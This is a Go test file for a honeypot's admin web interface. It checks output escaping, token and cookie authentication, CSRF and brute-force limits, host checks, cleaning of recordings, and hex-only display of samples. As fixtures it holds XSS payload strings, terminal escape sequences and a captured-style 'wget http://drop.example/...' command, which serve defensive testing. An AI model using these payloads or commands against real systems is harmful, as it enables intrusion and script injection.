package admin

import (
	"bufio"
	"context"
	"encoding/json"
	"fmt"
	"html"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"regexp"
	"strings"
	"testing"
	"testing/fstest"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/evidence"
	"github.com/the-it-dept/honeypot/internal/quarantine"
	"github.com/the-it-dept/honeypot/internal/record"
	"github.com/the-it-dept/honeypot/internal/store"
)

const (
	token = "correct horse battery staple"
	nasty = "\"'><script>alert(1)</script><img src=x onerror=alert(1)>\x1b]0;x\a\u202e{{.}}`${1}`javascript:alert(1)"
)

var sum = strings.Repeat("ab", 32)

func newServer(t *testing.T, tok string) (*Server, *store.Recent) {
	t.Helper()
	dir := t.TempDir()
	l, err := store.OpenLog(store.Options{Dir: dir + "/events", MinFree: 1})
	if err != nil {
		t.Fatal(err)
	}
	st, re := store.NewStats(100), store.NewRecent()
	x, err := store.OpenIndex(store.IndexOptions{Dir: dir + "/index"})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = x.Close() })
	asked, err := store.OpenPrompts(dir+"/prompts", 1<<20, 0, nil)
	if err != nil {
		t.Fatal(err)
	}
	book := evidence.New()
	journal := evidence.NewJournal()
	bus := event.NewBus("test", st, re, x, l, asked, book, journal)
	rec := &record.Dir{Path: dir + "/recordings"}
	r := rec.Start("sess1", 80, 24)
	r.Output([]byte("root@host:~# \x1b]52;c;aGk=\a\x1b[31mhi\x1b[0m\x1b[6n" + nasty))
	r.Input([]byte("secret typed text"))
	r.Close()
	src := netip.MustParseAddr("198.51.100.7")
	for i, k := range []event.Kind{event.ConnOpen, event.Login, event.Command, event.HTTPRequest, event.Download, event.FileUpload, event.Prompt, event.Forward, event.DNSQuery, event.Payload, event.ConnClose} {
		id := "sess1"
		if i > 8 {
			id = "sess2"
		}
		e := event.Event{Kind: k, Session: id, Service: "ssh", SrcIP: src, DstPort: 22, User: nasty, Password: nasty, Command: nasty, Path: nasty, URL: nasty, UserAgent: nasty, Host: nasty,
			File: nasty, Client: nasty, Method: nasty, Tags: []string{nasty}, Data: map[string]any{"accepted": true, "model": nasty, "conversation": []string{nasty, nasty}, "suppressed": 12, "target": nasty, "raw": nasty, nasty: nasty, "hassh": nasty}}
		if k == event.FileUpload {
			e.SHA256, e.Size = sum, 4
		}
		bus.Emit(e)
	}
	bus.Close()
	small := &quarantine.Store{Dir: dir + "/samples", MaxFile: 1}
	small.Put([]byte("too large"))
	t.Cleanup(func() { _ = l.Close() })
	return New(Options{Token: tok, Version: "test", Sensor: "sensor-1", Stats: st, Recent: re, Index: x, Prompts: asked, Evidence: book, Journal: journal, Events: dir + "/events", EventLog: l, Bus: bus, Active: func() int { return 3 }, Recordings: rec,
		Samples: fstest.MapFS{sum: {Data: []byte("\x7fELF<script>")}, "../x": {}, "note": {Data: []byte("not a sample")}}, Quarantine: small, Turned: func() (uint64, uint64) { return 2, 5 }}), re
}

func get(s *Server, path string, change ...func(*http.Request)) *httptest.ResponseRecorder {
	r := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:8099"+path, nil)
	r.Header.Set("Accept", "text/html")
	for _, f := range change {
		f(r)
	}
	w := httptest.NewRecorder()
	s.Handler().ServeHTTP(w, r)
	return w
}

var allPages = []string{"/", "/live", "/sessions", "/sessions?all=1&q=" + url.QueryEscape(nasty), "/sessions?service=" + url.QueryEscape(nasty), "/sessions/sess1", "/sessions/sess2",
	"/credentials", "/credentials?range=all", "/commands", "/commands?range=all", "/prompts", "/prompts?q=" + url.QueryEscape(nasty), "/sessions?interactive=1&before=99999999999999999999", "/samples", "/samples/" + sum,
	"/campaigns", "/campaigns?range=all", "/new", "/new?range=all", "/visitors", "/visitors?scripts=1&range=all"}

func TestPagesHoldNoMarkupFromAttackers(t *testing.T) {
	s, _ := newServer(t, "")
	for _, p := range allPages {
		safe(t, s, p)
	}
	if b := get(s, "/sessions/sess1").Body.String(); !strings.Contains(b, "alert(1)") || !strings.Contains(b, `data-recording="/recordings/sess1"`) {
		t.Error("the session page lacks its events or its recording")
	}
}

var (
	ourScript = regexp.MustCompile(`(?i)<script(?: type="module")? src="/static/[a-z]+\.js"></script>`)
	handler   = regexp.MustCompile(`(?i)<[^>]*\s(on\w+|style)=`)
	quoted    = regexp.MustCompile(`="[^"]*"`) // what is inside quotes cannot be an attribute
	outwards  = regexp.MustCompile(`(?i)href="\s*(javascript|http)`)
)

// safe gets a page and looks for what an attacker may have put there.
func safe(t *testing.T, s *Server, path string) string {
	t.Helper()
	w := get(s, path)
	b := w.Body.String()
	if w.Code != http.StatusOK {
		t.Fatalf("%s: %d %s", path, w.Code, b)
	}
	rest := ourScript.ReplaceAllString(b, "")
	if strings.Contains(strings.ToLower(rest), "<script") || strings.Contains(rest, "<img") || handler.MatchString(quoted.ReplaceAllString(rest, `=""`)) || strings.ContainsAny(rest, "\x1b\u202e") {
		t.Errorf("%s holds markup or controls from an attacker", path)
	}
	if outwards.MatchString(rest) {
		t.Errorf("%s links to something an attacker chose", path)
	}
	csp := w.Header().Get("Content-Security-Policy")
	if !strings.Contains(csp, "default-src 'none'") || strings.Contains(csp, "unsafe") || w.Header().Get("X-Content-Type-Options") != "nosniff" {
		t.Errorf("%s: headers %v", path, w.Header())
	}
	return b
}

func TestTheFirstPageTellsWhatHappened(t *testing.T) {
	s, _ := newServer(t, "")
	src, now := netip.MustParseAddr("192.0.2.9"), time.Now()
	for i, e := range []event.Event{
		{Kind: event.Login, User: "root", Password: "Pewter-1", Data: map[string]any{"accepted": true}},
		{Kind: event.BaitUsed, User: "root", Data: map[string]any{"bait": "database password", "in": "a login", "taken_by": "192.0.2.1", "taken_session": "a", "taken_where": "GET /.env", "after_s": 240, "sure": true}},
		{Kind: "persistence.key", User: "root", Key: "SHA256:k", Data: map[string]any{"comment": "mdrfckr" + nasty}},
		{Kind: event.Command, Command: "uname -a " + nasty},
		{Kind: event.AgentSaid, Command: nasty, Data: map[string]any{"model": "example-1" + nasty, "tool": nasty, "place": "a note in " + nasty}},
		{Kind: event.LootSent, Host: "api.telegram.org", Size: 40, Data: map[string]any{"place": "telegram bot 7012345678", "baits": []string{"AWS key"}, "text": nasty}},
	} {
		e.SrcIP, e.Session, e.Service, e.Time = src, "sess1", "ssh", now.Add(time.Duration(i)*time.Second)
		s.o.Journal.Write(e)
		s.o.Evidence.Write(e)
	}
	b := safe(t, s, "/")
	id := s.o.Journal.Of("sess1")
	b += safe(t, s, "/parties/"+id) + safe(t, s, "/sessions/sess1")
	if get(s, "/parties/none").Code != http.StatusNotFound {
		t.Error("there is a page of nobody")
	}
	for _, want := range []string{"Most likely it wanted to keep a way in for later", "from service to service", `<a href="/parties/` + id + `">the whole visit</a>`, `<a href="/parties/` + id + `">all that this visitor did</a>`, "said</dt>", "model example-1", "AI agent", "192.0.2.9 got in and changed the machine", "with the database password that was left as bait", "4 minutes after 192.0.2.1 was shown it by GET /.env", "looked at what machine it is", "had what they found sent to: telegram bot 7012345678, with AWS key", `href="/sessions/sess1"`, "SSH key SHA256:k"} {
		if !strings.Contains(b, want) {
			t.Errorf("%q is not in\n%s", want, b)
		}
	}
}

func TestCampaignPages(t *testing.T) {
	s, _ := newServer(t, "")
	for i, a := range []string{"192.0.2.9", "203.0.113.77", "198.51.100.200"} {
		e := event.Event{Session: fmt.Sprint("camp", i), Service: "ssh", SrcIP: netip.MustParseAddr(a), Time: time.Now()}
		for _, k := range []event.Kind{event.ConnOpen, event.Command, event.FileUpload, event.ConnClose} {
			x := e
			x.Kind = k
			switch k {
			case event.Command:
				x.Command = "wget http://drop.example/<script>alert(1)</script>; echo " + nasty
			case event.FileUpload:
				x.SHA256, x.Size, x.File = strings.Repeat("cd", 32), 900, nasty
			}
			s.o.Evidence.Write(x)
		}
	}
	l := s.o.Evidence.Campaigns(time.Time{})
	if len(l) != 1 || l[0].Sessions != 3 || l[0].Networks != 3 {
		t.Fatalf("campaigns %+v", l)
	}
	if b := safe(t, s, "/campaigns"); !strings.Contains(b, `href="/campaigns/`+l[0].ID+`"`) {
		t.Error("the campaign is not in the list")
	}
	b := safe(t, s, "/campaigns/"+l[0].ID)
	for _, want := range []string{"3 sessions from 3 networks", `href="/samples/` + strings.Repeat("cd", 32) + `"`, "203.0.113.77", "drop.example"} {
		if !strings.Contains(b, want) {
			t.Errorf("the page of the campaign lacks %q", want)
		}
	}
	if b := safe(t, s, "/new"); !strings.Contains(b, "drop.example") {
		t.Error("what is new is not on its page")
	}
	if w := get(s, "/campaigns/nosuch"); w.Code != http.StatusNotFound {
		t.Errorf("a campaign that is not there: %d", w.Code)
	}
}

// TestAFloodDoesNotLookLikeMuch sends more different passwords than a list keeps, so that the last ones stand there with
// the counts of others.
func TestAFloodDoesNotLookLikeMuch(t *testing.T) {
	s, _ := newServer(t, "")
	at := time.Now()
	try := func(pw string) {
		s.o.Stats.Write(event.Event{Kind: event.Login, Time: at, SrcIP: netip.MustParseAddr("192.0.2.9"), User: "root", Password: pw})
	}
	for range 3 {
		try("real")
	}
	for i := range 1000 {
		try(fmt.Sprint("flood", i))
	}
	b := get(s, "/credentials").Body.String()
	if !regexp.MustCompile(`1–\d+`).MatchString(b) || strings.Index(b, "real") > strings.Index(b, "flood") {
		t.Error("a password that was tried once stands there as if it had been tried often")
	}
}

func TestATokenGuardsEverything(t *testing.T) {
	s, _ := newServer(t, token)
	for _, p := range append([]string{"/metrics", "/events", "/debug/pprof/", "/recordings/sess1", "/samples/" + sum + "/hex", "/debug/pprof/heap"}, allPages...) {
		if w := get(s, p); w.Code != http.StatusSeeOther || w.Header().Get("Location") != "/login" {
			t.Errorf("%s without a token: %d", p, w.Code)
		}
		if w := get(s, p, func(r *http.Request) { r.Header.Set("Accept", "*/*") }); w.Code != http.StatusUnauthorized {
			t.Errorf("%s without a token, for a program: %d", p, w.Code)
		}
	}
	if b := get(s, "/login").Body.String(); strings.Contains(b, "sensor-1") || !strings.Contains(b, "admin token") {
		t.Error("the sign-in page says too much or too little")
	}
	if w := get(s, "/metrics", func(r *http.Request) { r.Header.Set("Authorization", "Bearer "+token) }); w.Code != http.StatusOK {
		t.Errorf("metrics with the token: %d", w.Code)
	}
	if w := get(s, "/metrics", func(r *http.Request) { r.Header.Set("Authorization", "Bearer "+token+"x") }); w.Code == http.StatusOK {
		t.Error("metrics with a wrong token")
	}
	if w := get(s, "/", func(r *http.Request) { r.AddCookie(&http.Cookie{Name: cookieName, Value: token}) }); w.Code == http.StatusOK {
		t.Error("the token itself is not a cookie")
	}
}

func signIn(s *Server, tok string, change ...func(*http.Request)) *httptest.ResponseRecorder {
	r := httptest.NewRequest(http.MethodPost, "http://127.0.0.1:8099/login", strings.NewReader(url.Values{"token": {tok}}.Encode()))
	r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	for _, f := range change {
		f(r)
	}
	w := httptest.NewRecorder()
	s.Handler().ServeHTTP(w, r)
	return w
}

func TestSignIn(t *testing.T) {
	s, _ := newServer(t, token)
	w := signIn(s, token)
	c := w.Result().Cookies()
	if w.Code != http.StatusSeeOther || len(c) != 1 || !c[0].HttpOnly || c[0].SameSite != http.SameSiteStrictMode || strings.Contains(c[0].Value, token) {
		t.Fatalf("%d %v", w.Code, c)
	}
	if w := get(s, "/", func(r *http.Request) { r.AddCookie(c[0]) }); w.Code != http.StatusOK {
		t.Fatalf("with the cookie: %d", w.Code)
	}
	if w := signIn(s, token, func(r *http.Request) { r.Header.Set("Sec-Fetch-Site", "cross-site") }); w.Code != http.StatusForbidden {
		t.Fatalf("a form on another site: %d", w.Code)
	}
	for range maxFailed {
		if w := signIn(s, "guess"); w.Code != http.StatusForbidden {
			t.Fatalf("a wrong token: %d", w.Code)
		}
	}
	if w := signIn(s, token); w.Code != http.StatusTooManyRequests {
		t.Fatalf("after many wrong tokens: %d", w.Code)
	}
	if w := get(s, "/", func(r *http.Request) { r.AddCookie(c[0]) }); w.Code != http.StatusOK {
		t.Fatal("guessing locked out somebody who was signed in")
	}
}

func TestAForeignHostNameIsRefused(t *testing.T) {
	s, _ := newServer(t, "")
	for host, ok := range map[string]bool{"127.0.0.1:8099": true, "localhost:9000": true, "[::1]:8099": true, "LOCALHOST": true, "evil.example": false, "127.0.0.1.evil.example:8099": false, "": false} {
		w := get(s, "/", func(r *http.Request) { r.Host = host })
		if (w.Code == http.StatusOK) != ok {
			t.Errorf("host %q: %d", host, w.Code)
		}
	}
}

func TestCheckAddress(t *testing.T) {
	for _, c := range []struct {
		addr, token string
		ok          bool
	}{{"127.0.0.1:8099", "", true}, {"[::1]:8099", "", true}, {"localhost:8099", "", true}, {"[::ffff:127.0.0.1]:1", "", true}, {":8099", "", false}, {"0.0.0.0:8099", "", false},
		{"localhost.evil.example:1", "", false}, {"203.0.113.1:1", "", false}, {":8099", token, true}, {":8099", "short", false}, {"127.0.0.1:1", "short", false}, {"nonsense", token, false}} {
		if err := Check(c.addr, c.token); (err == nil) != c.ok {
			t.Errorf("%q with token %q: %v", c.addr, c.token, err)
		}
	}
}

func TestRecordingIsCleaned(t *testing.T) {
	s, _ := newServer(t, "")
	b := get(s, "/recordings/sess1").Body.String()
	if !strings.Contains(b, `\u001b[31m`) || strings.Contains(b, "]52") || strings.Contains(b, "[6n") || strings.Contains(b, "secret typed") {
		t.Fatal(b)
	}
	for l := range strings.Lines(b) {
		if !json.Valid([]byte(l)) {
			t.Fatalf("%q", l)
		}
	}
	for _, p := range []string{"/recordings/..%2f..%2fx", "/recordings/none", "/sessions/none"} {
		if w := get(s, p); w.Code != http.StatusNotFound {
			t.Errorf("%s: %d", p, w.Code)
		}
	}
}

func TestSamplesAreOnlyEverHex(t *testing.T) {
	s, _ := newServer(t, "")
	w := get(s, "/samples/"+sum+"/hex")
	if b := w.Body.String(); !strings.Contains(b, "7f 45 4c 46") || strings.Contains(b, "\x7f") || w.Header().Get("Content-Type") != "text/plain; charset=utf-8" ||
		!strings.HasPrefix(w.Header().Get("Content-Disposition"), "attachment") {
		t.Fatalf("%v %q", w.Header(), b)
	}
	for _, p := range []string{"/samples/note", "/samples/note/hex", "/samples/..%2fx/hex", "/samples/" + strings.Repeat("A", 64) + "/hex"} {
		if w := get(s, p); w.Code != http.StatusNotFound {
			t.Errorf("%s: %d", p, w.Code)
		}
	}
	if b := get(s, "/samples").Body.String(); strings.Contains(b, "note") {
		t.Error("a file that is not a sample is listed")
	}
}

func TestPagesSayWhatIsMissing(t *testing.T) {
	s, _ := newServer(t, "")
	if b := get(s, "/").Body.String(); !strings.Contains(b, "1 files were hashed but not kept") {
		t.Error("no banner for samples that were refused")
	}
	if b := get(s, "/sessions/sess1").Body.String(); !strings.Contains(b, "12 events of a flood") {
		t.Error("a session does not say what was left out")
	}
}

func TestMetrics(t *testing.T) {
	s, _ := newServer(t, "")
	b := get(s, "/metrics").Body.String()
	for _, want := range []string{`honeypot_events_total{event="login"} 1`, `honeypot_service_events_total{service="ssh"} 11`, "honeypot_connections 3", "honeypot_source_networks_24h 1", "honeypot_samples_refused_total 1", "honeypot_connections_refused_total 2", "honeypot_connections_evicted_total 5"} {
		if !strings.Contains(b, want+"\n") {
			t.Errorf("no %s in\n%s", want, b)
		}
	}
	line := regexp.MustCompile(`^(# (HELP|TYPE) .*|[a-z_0-9]+(\{[a-z]+="([^"\\]|\\.)*"\})? [0-9.e+-]+)$`)
	for l := range strings.Lines(b) {
		if !line.MatchString(strings.TrimSuffix(l, "\n")) {
			t.Errorf("not in the format: %q", l)
		}
	}
}

func TestLiveStreamAndShutdown(t *testing.T) {
	s, re := newServer(t, "")
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(t.Context())
	done := make(chan error, 1)
	go func() { done <- s.Serve(ctx, l) }()
	res, err := http.Get("http://" + l.Addr().String() + "/events")
	if err != nil {
		t.Fatal(err)
	}
	defer res.Body.Close()
	br := bufio.NewReader(res.Body)
	next := func() string {
		for {
			b, err := br.ReadString('\n')
			if err != nil {
				t.Fatal(err)
			}
			if d, ok := strings.CutPrefix(b, "data: "); ok {
				return d
			}
		}
	}
	if b := next(); !strings.Contains(b, `"kind":"login"`) || strings.Contains(b, "<script") || strings.Contains(b, "\u202e") {
		t.Fatalf("%q", b)
	}
	re.Write(event.Event{Time: time.Now(), Kind: event.Command, Session: "z", Command: "new one"})
	if b := next(); !strings.Contains(b, "new one") {
		t.Fatalf("%q", b)
	}
	cancel()
	select {
	case err := <-done:
		if err != nil {
			t.Fatal(err)
		}
	case <-time.After(8 * time.Second):
		t.Fatal("still serving eight seconds after it was stopped")
	}
	_, _ = io.Copy(io.Discard, res.Body)
}

func TestNumbers(t *testing.T) {
	for n, want := range map[int]string{0: "0", 999: "999", 1000: "1\u2009000", 1234567: "1\u2009234\u2009567"} {
		if got := num(n); got != want {
			t.Errorf("%d: %q", n, got)
		}
	}
	if got := fmt.Sprint(size(512), size(20<<10), size(30<<20)); got != "512 B 20 KB 30 MB" && got != "512 B20 KB30 MB" {
		t.Error(got)
	}
}

// Every value in a list leads to the sessions that have it, whatever is in it.
func TestValuesLeadToTheirSessions(t *testing.T) {
	s, _ := newServer(t, "")
	link := regexp.MustCompile(`href="(/sessions\?[^"]*)"`)
	n := 0
	for _, p := range []string{"/", "/credentials", "/commands", "/sessions/sess1", "/samples/" + sum, "/prompts"} {
		for _, m := range link.FindAllStringSubmatch(get(s, p).Body.String(), -1) {
			n++
			if b := get(s, html.UnescapeString(m[1])).Body.String(); !strings.Contains(b, `href="/sessions/sess`) {
				t.Errorf("%s: %s finds nothing", p, m[1])
			}
		}
	}
	if n < 25 {
		t.Errorf("only %d links", n)
	}
}

// A flood takes the place of a session in memory. It is still found, and shown in full from the log.
func TestOldSessionsAreFoundAndShown(t *testing.T) {
	s, re := newServer(t, "")
	for i := range 3000 {
		re.Write(event.Event{Time: time.Now(), Kind: event.FileUpload, Session: fmt.Sprint("flood", i), SrcIP: netip.AddrFrom4([4]byte{203, 0, byte(i >> 8), byte(i)})})
	}
	if _, _, ok := re.Session("sess1"); ok {
		t.Fatal("it is still in memory, so this proves nothing")
	}
	if b := get(s, "/sessions?q=HUNTER+NO").Body.String(); !strings.Contains(b, "No session matches") {
		t.Error("something matches nonsense")
	}
	if b := get(s, "/sessions?q=198.51.100.0/24").Body.String(); !strings.Contains(b, "/sessions/sess1") || !strings.Contains(b, "/sessions/sess2") {
		t.Error("not found by its network")
	}
	if err := s.o.EventLog.Reopen(); err != nil { // writes what is in its buffer
		t.Fatal(err)
	}
	if b := get(s, "/sessions/sess1").Body.String(); strings.Count(b, `class="k"`) != 9 || strings.Contains(b, "are not shown") {
		t.Errorf("%d of its 9 events are shown", strings.Count(b, `class="k"`))
	}
}

func TestSessionPages(t *testing.T) {
	s, _ := newServer(t, "")
	for i := range 700 {
		s.o.Index.Write(event.Event{Time: time.Now(), Kind: event.Command, Session: fmt.Sprint("p", i), Service: "ssh", Command: "w", Data: map[string]any{"cwd": "/", "tty": i%7 == 0}})
	}
	seen := map[string]bool{}
	row, older := regexp.MustCompile(`href="/sessions/(p\d+)"`), regexp.MustCompile(`href="([^"]*)">Older`)
	pages := 0
	for p := "/sessions?service=ssh&q=w"; p != "" && pages < 9; pages++ {
		b := get(s, p).Body.String()
		for _, m := range row.FindAllStringSubmatch(b, -1) {
			seen[m[1]] = true
		}
		p = ""
		if m := older.FindStringSubmatch(b); m != nil {
			p = html.UnescapeString(m[1])
		}
	}
	if pages != 3 || len(seen) != 700 {
		t.Errorf("%d sessions on %d pages", len(seen), pages)
	}
	if b := get(s, "/sessions?interactive=1").Body.String(); len(row.FindAllString(b, -1)) != 100 {
		t.Errorf("%d at a terminal", len(row.FindAllString(b, -1)))
	}
}

// What the model said is next to what it was asked, or why it said nothing.
func TestPromptShowsItsAnswer(t *testing.T) {
	for _, c := range []struct {
		data          map[string]any
		reply, lacked string
	}{
		{map[string]any{"outcome": "answered", "reply": "391"}, "391", ""},
		{map[string]any{"outcome": "asked for a tool", "reply": "", "called": "shell {}"}, "shell {}", ""},
		{map[string]any{"outcome": "answered", "reply": ""}, "", "an empty answer"},
		{map[string]any{"outcome": "answered"}, "", "the answer was not kept"},
		{map[string]any{"outcome": "no such model"}, "", "no answer: no such model"},
	} {
		room := 1 << 10
		if p := newPrompt(event.Event{Data: c.data}, &room); p.Reply != c.reply || p.Lacked != c.lacked {
			t.Errorf("%v: %q, %q", c.data, p.Reply, p.Lacked)
		}
	}
}

// The whole request of a prompt can be read on the page, and long ones cannot make it slow.
func TestPromptShowsItsRequest(t *testing.T) {
	room := 100 << 10
	e := event.Event{Command: "hi", Data: map[string]any{"model": "m", "request": map[string]any{"messages": []any{map[string]any{"role": "system", "content": "<b>be kind</b>"}}}}}
	if p := newPrompt(e, &room); len(p.About) != 1 || !strings.Contains(p.About[0].Text, "\n      \"content\": \"<b>be kind</b>\",\n") {
		t.Errorf("%+v", p.About)
	}
	total := 0
	for range 100 {
		p := newPrompt(event.Event{Data: map[string]any{"request": map[string]any{"prompt": strings.Repeat("é", 1<<19)}}}, &room)
		if total += len(p.About[0].Text); !strings.Contains(p.About[0].Text, "bytes more") {
			t.Fatal("it does not say that there is more")
		}
	}
	if total > 120<<10 {
		t.Errorf("%d bytes on one page", total)
	}
}

// The pages say on which machine something was, and one leads through all of a visit.
func TestPagesOfTheSite(t *testing.T) {
	s, _ := newServer(t, "")
	s.o.Machines = []string{"gpu-2", "gpu-2-bmc"}
	log, err := store.OpenLog(store.Options{Dir: s.o.Events, MinFree: 1})
	if err != nil {
		t.Fatal(err)
	}
	at := time.Now().Add(-time.Minute)
	for i, e := range []event.Event{
		{Kind: event.ConnOpen, Session: "out"}, {Kind: event.Login, Session: "out", User: "root", Password: "x", Data: map[string]any{"accepted": true}}, {Kind: event.Command, Session: "out", Command: "ssh gpu-2"},
		{Kind: event.ConnOpen, Session: "far", Machine: "gpu-2", Data: map[string]any{"from_session": "out"}},
		{Kind: event.Login, Session: "far", Machine: "gpu-2", User: "root", Key: "SHA256:x", Data: map[string]any{"accepted": true}},
		{Kind: event.Command, Session: "far", Machine: "gpu-2", Command: "nvidia-smi"},
	} {
		e.Time, e.Service, e.SrcIP, e.ID = at.Add(time.Duration(i)*time.Second), "ssh", netip.MustParseAddr("192.0.2.77"), fmt.Sprint("e", i)
		for _, k := range []event.Sink{s.o.Index, s.o.Recent, s.o.Journal, log} {
			k.Write(e)
		}
	}
	if err := log.Close(); err != nil {
		t.Fatal(err)
	}
	id := s.o.Journal.Of("out")
	for _, x := range []struct{ page, want string }{
		{"/sessions", `<span class="tag">on gpu-2, from out</span>`}, {"/sessions", `<option value="gpu-2-bmc">`},
		{"/sessions?machine=gpu-2", "nvidia-smi"}, {"/sessions?from=out", "nvidia-smi"},
		{"/sessions/far", `<a href="/sessions/out">session out</a>`}, {"/sessions/far", `<a href="/visits/far">`}, {"/sessions/out", `<a href="/sessions/far">`},
		{"/visits/out", "<td>gpu-2</td>"}, {"/visits/far", "ssh gpu-2"},
		{"/parties/" + id, "on gpu-2, from the first machine, as root with the key SHA256:x"},
	} {
		if b := html.UnescapeString(get(s, x.page).Body.String()); !strings.Contains(b, x.want) {
			t.Errorf("%s: no %s in\n%s", x.page, x.want, b)
		}
	}
	for page, not := range map[string]string{"/sessions?machine=first": "nvidia-smi", "/sessions?machine=others": ">ssh gpu-2", "/sessions/sess1": "opened from", "/visits/out": "sess1"} {
		if b := get(s, page).Body.String(); strings.Contains(b, not) {
			t.Errorf("%s has %s", page, not)
		}
	}
	if c := get(s, "/visits/nobody").Code; c != 404 {
		t.Errorf("a visit of nobody: %d", c)
	}
}
